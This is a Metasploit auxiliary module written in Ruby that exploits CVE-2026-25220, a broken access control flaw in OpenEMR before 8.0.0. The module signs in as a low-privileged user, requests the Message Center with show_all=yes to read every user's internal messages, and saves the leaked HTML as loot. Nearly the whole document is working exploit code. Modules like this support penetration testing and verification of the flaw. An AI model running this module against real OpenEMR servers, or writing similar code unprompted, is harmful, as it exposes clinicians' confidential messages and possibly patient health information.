##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message Center Cross-User Disclosure via show_all',
        'Description' => %q{
          Broken access control / information disclosure (CWE-639) in OpenEMR prior to
          8.0.0. interface/main/messages/messages.php passes the GET parameter show_all
          directly to getPnotesByUser(); show_all=yes matches assigned_to LIKE '_%' (all
          users) with no admin ACL check on the data fetch (the admin/super check only
          hides the "Show All" link). Any authenticated user can read every user's
          internal Message Center messages via messages.php?show_all=yes.

          This auxiliary module authenticates as a low-privileged user (two-phase
          OpenEMR login that finalizes on main.php?token_main=...), then performs a
          differential read against the Message Center: it requests show_all=no and
          show_all=yes and confirms cross-user disclosure when an admin-owned message
          marker is absent in the first response but present in the second.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # module author / amender
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25220']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site/group identifier', 'default']),
        OptString.new('MARKER', [true, 'Unique marker (admin-owned message title) to confirm disclosure', 'AMNDRLEAKx7'])
      ]
    )
  end

  def fail_markers
    ['login_screen.php', 'authentication']
  end

  def session_invalid?(body)
    return true if body.nil?

    return true if body.include?('Site ID is missing')
    return true if body.include?('session timeout')
    return true if body.downcase.include?('session_timeout')

    false
  end

  # Phase 1: GET login_screen.php to seed the PHP session.
  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return nil unless res

    res.get_cookies
  end

  # Phase 2: POST credentials, then finalize via main.php?token_main=...
  def login(cookies)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to login request')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    # Detect failure only by failure markers, never by status code.
    if location.include?('login_screen.php') || body.include?('login_screen.php') || body.include?('error=1')
      print_error('Authentication failed (redirected back to login screen)')
      return nil
    end

    # Refresh cookies -- the PHP session id rotates on successful login.
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    # Two-phase login: finalize the session by fetching main.php?token_main=...
    unless location.include?('token_main')
      print_error('Login did not return the expected token_main redirect; cannot finalize session')
      return nil
    end

    final = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main.php'),
      'cookie' => cookies,
      'vars_get' => parse_token_main(location)
    )

    unless final
      print_error('No response when finalizing session (token_main)')
      return nil
    end

    fin_cookies = final.get_cookies
    cookies = fin_cookies unless fin_cookies.nil? || fin_cookies.empty?

    cookies
  end

  def parse_token_main(location)
    vars = { 'site' => datastore['SITE'] }
    query = location.to_s.split('?', 2)[1]
    return vars unless query

    query.split('&').each do |pair|
      k, v = pair.split('=', 2)
      next if k.nil?

      vars[k] = v.to_s if k == 'token_main'
    end
    vars
  end

  # Fetch the Message Center with a given show_all value (cookie threaded, site passed).
  def fetch_messages(cookies, show_all)
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'messages', 'messages.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        'show_all' => show_all
      }
    )
  end

  def run
    marker = datastore['MARKER']

    cookies = seed_session
    if cookies.nil?
      print_error('Could not reach OpenEMR login_screen.php to seed a session')
      return
    end

    cookies = login(cookies)
    return if cookies.nil?

    print_good("Authenticated as low-privileged user '#{datastore['USERNAME']}'")

    # Baseline request: show_all=no (own messages only).
    base = fetch_messages(cookies, 'no')
    if base.nil?
      print_error('No response from messages.php (show_all=no)')
      return
    end

    base_body = base.body.to_s
    if session_invalid?(base_body) || fail_markers.any? { |m| base_body.include?(m) }
      print_error('Session invalid / not authenticated when reading Message Center')
      return
    end

    baseline_has_marker = base_body.include?(marker)

    # Exploit request: show_all=yes (all users' messages, no ACL on fetch).
    leak = fetch_messages(cookies, 'yes')
    if leak.nil?
      print_error('No response from messages.php (show_all=yes)')
      return
    end

    leak_body = leak.body.to_s

    if session_invalid?(leak_body) || fail_markers.any? { |m| leak_body.include?(m) }
      print_error('Session invalid / failure marker in show_all=yes response')
      return
    end

    unless leak_body.include?(marker)
      print_error("Marker '#{marker}' not disclosed under show_all=yes (target may be patched or marker absent)")
      return
    end

    if baseline_has_marker
      print_warning("Marker '#{marker}' is also visible under show_all=no; this may be the user's own message, not a cross-user leak")
      return
    end

    print_good("Cross-user disclosure confirmed (CVE-2026-25220): admin-owned message '#{marker}' is hidden under show_all=no but disclosed under show_all=yes to low-priv user '#{datastore['USERNAME']}'")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      sname: (ssl ? 'https' : 'http'),
      name: self.name,
      refs: references,
      info: "Message Center cross-user disclosure via show_all=yes; marker '#{marker}' leaked"
    )

    path = store_loot(
      'openemr.messages.disclosure',
      'text/html',
      rhost,
      leak_body,
      'openemr_message_center_show_all.html',
      'OpenEMR Message Center cross-user disclosure (show_all=yes)'
    )
    print_good("Disclosed Message Center content stored in: #{path}")
  end
end